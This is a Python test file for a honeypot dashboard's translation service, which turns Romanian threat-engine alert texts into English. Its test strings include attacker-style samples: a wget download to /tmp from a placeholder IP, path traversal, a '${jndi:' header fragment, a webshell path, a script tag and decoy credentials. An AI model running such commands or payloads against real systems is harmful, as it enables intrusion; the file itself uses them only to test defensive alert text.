"""services/translate.py: every Romanian engine text has an English version; unknown text passes through.

The engine's own text tables (threat-engine/texts.py, recommendations.py) are loaded read-only, so a
new engine rule without a dashboard translation fails here instead of showing Romanian in the UI.
"""

import importlib.util
import os

import pytest

from conftest import ENGINE_DIR, assert_english
from services import translate as tr


def _load_engine_module(name):
    path = os.path.join(ENGINE_DIR, f"{name}.py")
    if not os.path.exists(path):
        pytest.skip(f"threat-engine/{name}.py not found")
    spec = importlib.util.spec_from_file_location(f"_te_{name}", path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


@pytest.fixture(scope="module")
def te_texts():
    return _load_engine_module("texts")


@pytest.fixture(scope="module")
def te_recs():
    return _load_engine_module("recommendations")


# --- tables round-trip -----------------------------------------------------------------------------

@pytest.mark.parametrize("label,english", list(tr.RULE_LABELS.items()))
def test_rule_labels_command_template(label, english):
    ro = f"{label} (wget): cd /tmp; wget http://198.51.100.7/x"
    assert tr.translate_reason(ro) == f"{english} (wget): cd /tmp; wget http://198.51.100.7/x"
    assert tr.translate_reason(label) == english


@pytest.mark.parametrize("label,english", list(tr.RULE_LABELS.items()))
def test_rule_labels_web_templates(label, english):
    assert tr.translate_reason(f"{label} (../) pe ruta: /a/../b") == f"{english} (../) on path: /a/../b"
    # HTTP_FIELD_TEMPLATE: match found in the User-Agent
    assert (tr.translate_reason(f"{label} (${{jndi: in User-Agent) pe ruta: /")
            == f"{english} (${{jndi: in User-Agent) on path: /")


def test_web_template_path_part_only_replaced_once():
    out = tr.translate_reason("cauta un webshell (shell.php) pe ruta: /shell.php?x= pe ruta: y")
    assert out == "looks for a webshell (shell.php) on path: /shell.php?x= pe ruta: y"


def test_command_containing_pe_ruta_is_not_rewritten():
    # "): " (command template) comes before " pe ruta: " -> it is part of the attacker's command
    out = tr.translate_reason("descarcare (wget): wget x pe ruta: y")
    assert out == "download (wget): wget x pe ruta: y"


@pytest.mark.parametrize("old,new", tr.PREFIXES)
def test_prefixes(old, new):
    assert tr.translate_reason(old + "PAYLOAD") == new + "PAYLOAD"


@pytest.mark.parametrize("old,new", tr.SUFFIXES)
def test_suffixes(old, new):
    ro = "login cu secret-momeala (parola Wi-Fi din hostapd.conf): admin:w7Kq2mVx9pLz" + old
    out = tr.translate_reason(ro)
    assert out == "login with decoy secret (Wi-Fi password from hostapd.conf): admin:w7Kq2mVx9pLz" + new


@pytest.mark.parametrize("ro,en", list(tr.SECRET_LABELS.items()))
def test_secret_labels(ro, en):
    out = tr.translate_reason(f"citeste fisier-momeala ({ro} din chap-secrets): cat chap-secrets")
    assert out == f"reads decoy file ({en} from chap-secrets): cat chap-secrets"


def test_file_download_without_url():
    assert tr.translate_reason("descarcare fisier suspect: necunoscut") == "suspicious file download: unknown"


@pytest.mark.parametrize("ro,en", list(tr.RECOMMENDATIONS.items()))
def test_recommendations(ro, en):
    assert tr.translate_recommendation(ro) == en
    assert_english(en)


@pytest.mark.parametrize("ro,en", list(tr.FAMILIES.items()))
def test_families(ro, en):
    assert tr.translate_family(ro) == en
    rec = tr.translate_family_record({"label": ro, "ips": ["1.2.3.4"], "common_behavior": ["proto:SSH"]})
    assert rec["label"] == en and rec["ips"] == ["1.2.3.4"]


@pytest.mark.parametrize("ro,en", list(tr.STAGES.items()))
def test_stage_signs(ro, en):
    assert tr.translate_sign(f"stage:{ro}") == f"stage:{en}"


@pytest.mark.parametrize("ro,en", list(tr.CAMPAIGN_REASONS.items()))
def test_campaign_reasons(ro, en):
    out = tr.translate_campaign({"reasons": [ro, "unknown reason"], "ips": ["1.1.1.1"]})
    assert out["reasons"] == [en, "unknown reason"] and out["ips"] == ["1.1.1.1"]


# --- brute-force regexes ---------------------------------------------------------------------------

@pytest.mark.parametrize("ro,en", [
    ("atac brute-force detectat (5 parole gresite in 10 minute)",
     "brute-force attack detected (5 wrong passwords in 10 minutes)"),
    ("atac brute-force detectat (12 parole gresite in 1 minut)",
     "brute-force attack detected (12 wrong passwords in 1 minutes)"),
    ("brute force distribuit pe contul root: 20 IP-uri, fiecare cu cel mult 2 parole gresite in 10 minute",
     "distributed brute force on account root: 20 IPs, each with at most 2 wrong passwords in 10 minutes"),
    ("brute force distribuit pe contul a: b: 3 IP-uri, fiecare cu cel mult 2 parole gresite in 10 minute",
     "distributed brute force on account a: b: 3 IPs, each with at most 2 wrong passwords in 10 minutes"),
])
def test_brute_force_regexes(ro, en):
    assert tr.translate_reason(ro) == en


# --- pass-through ------------------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    "something new from the engine", "<script>alert(1)</script>", "atac brute-force detectat (x)",
    "\u202e\U0001F4A3", "A" * 100_000, "descarcare", "descarcare fisier suspect", "Shellshock-ish",
])
def test_unknown_text_unchanged(text):
    out = tr.translate_reason(text)
    if text == "descarcare":
        assert out == "download"
    else:
        assert out == text
    assert tr.translate_recommendation(text) == text
    assert tr.translate_family(text) == text
    assert tr.translate_sign(text) == text


@pytest.mark.parametrize("value", [None, "", 0, 5, [], {}])
def test_non_text_inputs(value):
    assert tr.translate_reason(value) == (value or "")
    assert tr.translate_recommendation(value) == (value or "")
    assert tr.translate_family(value) == value
    assert tr.translate_sign(value) == value
    assert tr.translate_family_record(value) == value if not isinstance(value, dict) else True
    assert tr.translate_campaign("x") == "x"


def test_empty_records():
    assert tr.translate_family_record({}) == {"label": None, "common_behavior": []}
    assert tr.translate_campaign({}) == {"reasons": []}


def test_rule_labels_longest_first():
    """A label that is a prefix of a later one would shadow it (dict order = match order)."""
    keys = list(tr.RULE_LABELS)
    for i, short in enumerate(keys):
        for longer in keys[i + 1:]:
            assert not longer.startswith(short + " ("), (short, longer)


# --- coverage against the engine's own tables ----------------------------------------------------

def test_every_engine_rule_label_is_translated(te_texts):
    missing = sorted(set(te_texts.RULE_LABELS.values()) - set(tr.RULE_LABELS))
    assert not missing


def test_every_engine_recommendation_is_translated(te_recs):
    texts = {r for _, r in te_recs.RECOMMENDATIONS} | {te_recs.DEFAULT_RECOMMENDATION}
    missing = sorted(t for t in texts if t not in tr.RECOMMENDATIONS)
    assert not missing


def test_every_engine_family_campaign_secret_stage_is_translated(te_texts):
    assert not set(te_texts.FAMILY_LABELS.values()) - set(tr.FAMILIES)
    assert not set(te_texts.CAMPAIGN_REASONS.values()) - set(tr.CAMPAIGN_REASONS)
    assert not set(te_texts.SECRET_LABELS.values()) - set(tr.SECRET_LABELS)
    assert not set(te_texts.STAGE_LABELS.values()) - set(tr.STAGES)


def _sample_fields(te_texts):
    return {
        "label": "", "command": "cat /etc/x", "url": "http://198.51.100.7/x", "path": "/x", "user": "root",
        "password": "toor", "port": 2323, "count": 5, "minutes": 10, "quiet": 2, "match": "wget",
        "file": "hostapd.conf", "secret": te_texts.SECRET_LABELS["wifi_password"],
    }


def test_every_engine_reason_template_comes_out_english(te_texts):
    fields = _sample_fields(te_texts)
    for code, template in te_texts.REASON_TEMPLATES.items():
        out = tr.translate_reason(template.format_map(fields))
        assert_english(out)
    # file_download without a URL uses texts.UNKNOWN
    out = tr.translate_reason(te_texts.REASON_TEMPLATES["file_download"].format_map({**fields, "url": te_texts.UNKNOWN}))
    assert_english(out)


def test_every_engine_rule_template_comes_out_english(te_texts):
    fields = _sample_fields(te_texts)
    for code, label in te_texts.RULE_LABELS.items():
        for template in (te_texts.COMMAND_TEMPLATE, te_texts.HTTP_TEMPLATE, te_texts.HTTP_FIELD_TEMPLATE):
            text = template.format_map({**fields, "label": label, "field": "User-Agent"})
            assert_english(tr.translate_reason(text))


def test_every_engine_secret_inside_honeytoken_templates(te_texts):
    for secret in te_texts.SECRET_LABELS.values():
        for key in ("honeytoken_read", "honeytoken_login"):
            text = te_texts.REASON_TEMPLATES[key].format_map({
                "secret": secret, "file": "chap-secrets", "command": "cat chap-secrets", "user": "a", "password": "b"})
            assert_english(tr.translate_reason(text))


def test_every_engine_technique_has_a_tactic():
    from config import TECHNIQUE_TACTIC
    te_tech = _load_engine_module("attack_techniques")
    missing = sorted({code for _, code, _ in te_tech.TECHNIQUES} - set(TECHNIQUE_TACTIC))
    assert not missing, missing
